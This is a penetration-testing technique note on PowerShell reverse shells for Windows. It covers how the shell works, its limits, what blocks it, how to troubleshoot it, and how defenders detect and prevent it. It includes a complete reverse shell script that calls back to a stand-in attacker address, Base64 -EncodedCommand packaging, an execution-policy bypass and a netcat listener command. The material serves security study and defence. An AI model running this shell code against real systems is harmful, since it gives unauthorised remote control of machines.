---
title: "Windows Shells"
created: 2026-12-25
updated: 2026-12-25
type: technique
tags: [technique, shells, windows, powershell, detection]
---

# Windows Shells

A shell on Windows behaves differently from one on Linux. There is no `/bin/bash`, no `pty.spawn`, and PowerShell is watched more closely than any Linux shell.

This note explains how a PowerShell reverse shell works inside, why it feels so limited, what gets in its way, and what it leaves behind. The one-liners are in [[Shells and Listeners]], the `cmd` basics in [[cmd]].

The scripts ran with PowerShell 7.4 on Linux against a netcat listener. Everything that exists only on Windows (ConPTY, AMSI, event logs) is described from the Microsoft documentation and wasn't run.

---

## cmd or PowerShell?

| | `cmd.exe` | PowerShell |
|--|-----------|------------|
| What it can do | Start programs, copy files | Everything .NET can: network, registry, Active Directory |
| Passes data as | Text | Objects |
| What is recorded | Its start and command line, if that is switched on | In addition the full text of what runs |
| Good for | A few quiet commands | Work that needs more |

Two versions of PowerShell exist side by side. **Windows PowerShell 5.1** (`powershell.exe`) is part of Windows. **PowerShell 7** (`pwsh.exe`) has to be installed and is rare on servers.

---

## How the Reverse Shell Works

Stripped of its short names, the famous one-liner is a small loop:

![The script connects and sends a prompt, you send a line, Invoke-Expression runs it, and the result goes back as text with the next prompt](../Attachments/figures/powershell-shell-loop.svg)

```powershell
$client = New-Object System.Net.Sockets.TCPClient('192.0.2.10', 443)
$stream = $client.GetStream()
$reader = New-Object System.IO.StreamReader($stream)
$writer = New-Object System.IO.StreamWriter($stream); $writer.AutoFlush = $true

while ($true) {
    $writer.Write("PS $((Get-Location).Path)> ")
    $line = $reader.ReadLine()
    if ($null -eq $line -or $line -eq 'exit') { break }
    try   { $writer.Write((. { Invoke-Expression $line } 2>&1 | Out-String)) }
    catch { $writer.WriteLine($_.Exception.Message) }
}
$client.Close()
```

- **`Invoke-Expression` runs the line in the same process.** Variables and the current directory stay from one line to the next.
- **`Out-String`** turns the result, which is an object, into text for the socket.
- **`. { ... } 2>&1`** collects error messages. The usual short form `Invoke-Expression $line 2>&1` doesn't: in the test, `Get-Item nope` returned nothing at all, only the next prompt.
- **`try` and `catch`** keep the shell alive. Without them, one command that throws an error ended the whole script, and the connection with it.

The last two are why many one-liners seem to swallow errors or die for no reason.

### Passing It On the Command Line

Quotes get lost on the way through `cmd`, a web request or a scheduled task. PowerShell accepts a whole script as Base64, but only as **UTF-16LE**:

```bash
iconv -t UTF-16LE < shell.ps1 | base64 -w0
```

```powershell
powershell -NoProfile -EncodedCommand dwBoAG8AYQBtAGkA      # whoami
```

If you forget `iconv`, PowerShell reads two letters as one character, and the error message contains Chinese characters: `The term '敇⵴慄整...' is not recognized`.

Encoding is packaging, not hiding. Logs show the decoded text, and `-EncodedCommand` itself is a well-known alarm.

---

## Why It Feels Broken

The loop reads one line, runs it and sends the result. No console is involved, so everything that needs one fails:

| You try | What happens |
|---------|--------------|
| An interactive program: `diskpart`, `ssh`, `python` | It hangs or ends at once |
| A command that asks something (`Read-Host`, a password prompt) | The question appears on the target, not with you, and the shell waits |
| `Ctrl+C` | Stops **your** listener |
| Arrow keys and Tab | Strange characters |
| A command that never ends, like `ping -t` | No output, because it is sent only when the command is done |

Avoid it by choosing commands that end and don't ask: `ping -n 4`, `-Confirm:$false`, `Start-Process` for something that should run on by itself.

### The Repair: ConPTY

Since version 1809, Windows 10 has the **pseudoconsole** (ConPTY), the counterpart of the Linux pseudo-terminal. A helper on the target creates it, starts the shell in it, and connects it to the socket:

![Ctrl+C travels as the byte 03 through the helper into the pseudoconsole, which stops the program and not the shell](../Attachments/figures/conpty-path.svg)

A known tool for this is ConPtyShell. Your own terminal has to be in raw mode and tell its size. The project documents this for the listener:

```bash
stty raw -echo; (stty size; cat) | nc -lvnp 443
```

On older systems there is no ConPTY, and the shell stays line by line.

### Often Better: A Real Login

With valid credentials you don't need any of this. WinRM gives a proper PowerShell session, SSH and RDP a full terminal or desktop. They are encrypted, stable and leave ordinary login events. See [[Remote Execution & Lateral Movement]] and [[RDP]].

---

## What Gets in the Way

### Execution Policy

`running scripts is disabled on this system` is the first message many people meet. It only affects script **files** and is a protection against accidents. `-ExecutionPolicy Bypass` or `-EncodedCommand` go past it without any trick. Microsoft lists it among the features that don't form a security boundary by themselves.

### Constrained Language Mode

With an allow list for programs (App Control for Business, or AppLocker), PowerShell runs untrusted code in a reduced language. Most cmdlets work, but most of .NET doesn't, so the script above fails in its first line:

```text
PS> $ExecutionContext.SessionState.LanguageMode
ConstrainedLanguage

PS> New-Object System.Net.Sockets.TCPClient('192.0.2.10', 443)
Cannot create type. Only core types are supported in this language mode.

PS> [Net.Dns]::GetHostName()
Cannot invoke method. Method invocation is supported only on core types in this language mode.

PS> Add-Type -TypeDefinition 'public class X{}'
Cannot add type. Definition of new types is not supported in this language mode.
```

Only the policy makes it a protection. Setting the variable by hand, as in this test, is meant for trying it out. For a tester it is a clear sign that an allow list is active, so other programs will be blocked too.

### AMSI

PowerShell passes every script to the installed antivirus **right before it runs**, already decoded. That is why obfuscation and Base64 help little against it. How it fits in with the other sensors is in [[EDR]].

### 32 or 64 Bit

A 32-bit process on 64-bit Windows is sent to `C:\Windows\SysWOW64` when it asks for `System32`, and sees another part of the registry. Tools then find nothing or crash.

```powershell
[Environment]::Is64BitProcess                                   # False = 32 bit
C:\Windows\Sysnative\WindowsPowerShell\v1.0\powershell.exe      # start the 64-bit one from there
```

---

## When No Shell Arrives

Go through it from the outside in:

| Check | How |
|-------|-----|
| Does the target reach you at all? | `Test-NetConnection 192.0.2.10 -Port 443`, or a request to your web server |
| Does your command run? | `ping -n 1 192.0.2.10` while `tcpdump icmp` runs on your side |
| Is PowerShell there and allowed? | Try `powershell -c whoami` with the output written to a file |
| Did the antivirus stop it? | `Get-MpThreatDetection`. The connection comes and closes at once |
| Did quotes break it? | Use `-EncodedCommand` |
| Did the parent end? | A shell from a service or a web request may be killed with it. `Start-Process` gives it a life of its own |

The general list for all systems is in [[Shells and Listeners]].

---

## Detection

PowerShell is one of the best-recorded parts of Windows, if the settings are on:

| Source | What it shows |
|--------|---------------|
| **4104**, Script Block Logging | The full text of each script, decoded. Even with the setting off, PowerShell records blocks that contain typical signs of malicious scripts |
| **4688** or Sysmon 1 | Command line and parent process |
| Sysmon 3 | The network connection of `powershell.exe` |
| Transcription | Input **and output** as a text file, best written to a share that users can't read |

```powershell
# Switch on Script Block Logging (Windows PowerShell 5.1)
$p = 'HKLM:\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging'
New-Item $p -Force | Out-Null
Set-ItemProperty $p -Name EnableScriptBlockLogging -Value 1

# Search for the reverse shell from this page
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} |
    Where-Object Message -match 'TCPClient' | Select-Object TimeCreated, Message
```

PowerShell 7 has its own log (`PowerShellCore/Operational`) and its own registry key (`...\Microsoft\PowerShellCore\ScriptBlockLogging`). Someone who only configures 5.1 doesn't see it.

Good questions for a search:

- `powershell.exe` as a child of `w3wp.exe`, `winword.exe`, `sqlservr.exe` or `wmiprvse.exe`
- Command lines with `-enc`, `-w hidden`, `DownloadString` or `FromBase64String`
- A PowerShell process with a connection that lasts for hours

Event details and queries are in [[Windows Event IDs & Attack Patterns]].

### Prevention

- An allow list with App Control, which brings Constrained Language Mode with it. Of all measures here this one changes most.
- Script Block Logging everywhere, sent to a central place. The log can contain passwords, so restrict who reads it, or use Protected Event Logging.
- Remove PowerShell 2.0. It has neither AMSI nor this logging. Windows 11 24H2 and Windows Server 2025 dropped it, older systems may still have it.
- No direct way out for servers. A reverse shell needs a connection to the outside.

---

## Related Notes

- [[Shells and Listeners]] — listeners, one-liners, stabilisation on Linux
- [[File Transfers]] — getting tools in and results out
- [[Restricted Shells]] — the same idea on Linux
- [[EDR]] — AMSI, hooks and the kernel view
- [[Windows Tokens]] — whose rights the shell has
- [[Windows Event IDs & Attack Patterns]] — the events in detail
- [[Post-Shell Actions]] — what to do next

---

## References

- [Microsoft Learn: Creating a Pseudoconsole session](https://learn.microsoft.com/en-us/windows/console/creating-a-pseudoconsole-session)
- [Microsoft: Introducing the Windows Pseudo Console (ConPTY)](https://devblogs.microsoft.com/commandline/windows-command-line-introducing-the-windows-pseudo-console-conpty/)
- [ConPtyShell](https://github.com/antonioCoco/ConPtyShell)
- [Microsoft Learn: PowerShell security features](https://learn.microsoft.com/en-us/powershell/scripting/security/security-features)
- [Microsoft Learn: about_Language_Modes](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_modes)
- [Microsoft Learn: about_Logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging?view=powershell-5.1) and [about_Logging_Windows](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- [PowerShell Team: PowerShell ♥ the Blue Team](https://devblogs.microsoft.com/powershell/powershell-the-blue-team/)
- [Microsoft Support: PowerShell 2.0 removal from Windows](https://support.microsoft.com/en-us/topic/powershell-2-0-removal-from-windows-fe6d1edc-2ed2-4c33-b297-afe82a64200a)
- [MITRE ATT&CK: T1059.001 PowerShell](https://attack.mitre.org/techniques/T1059/001/)
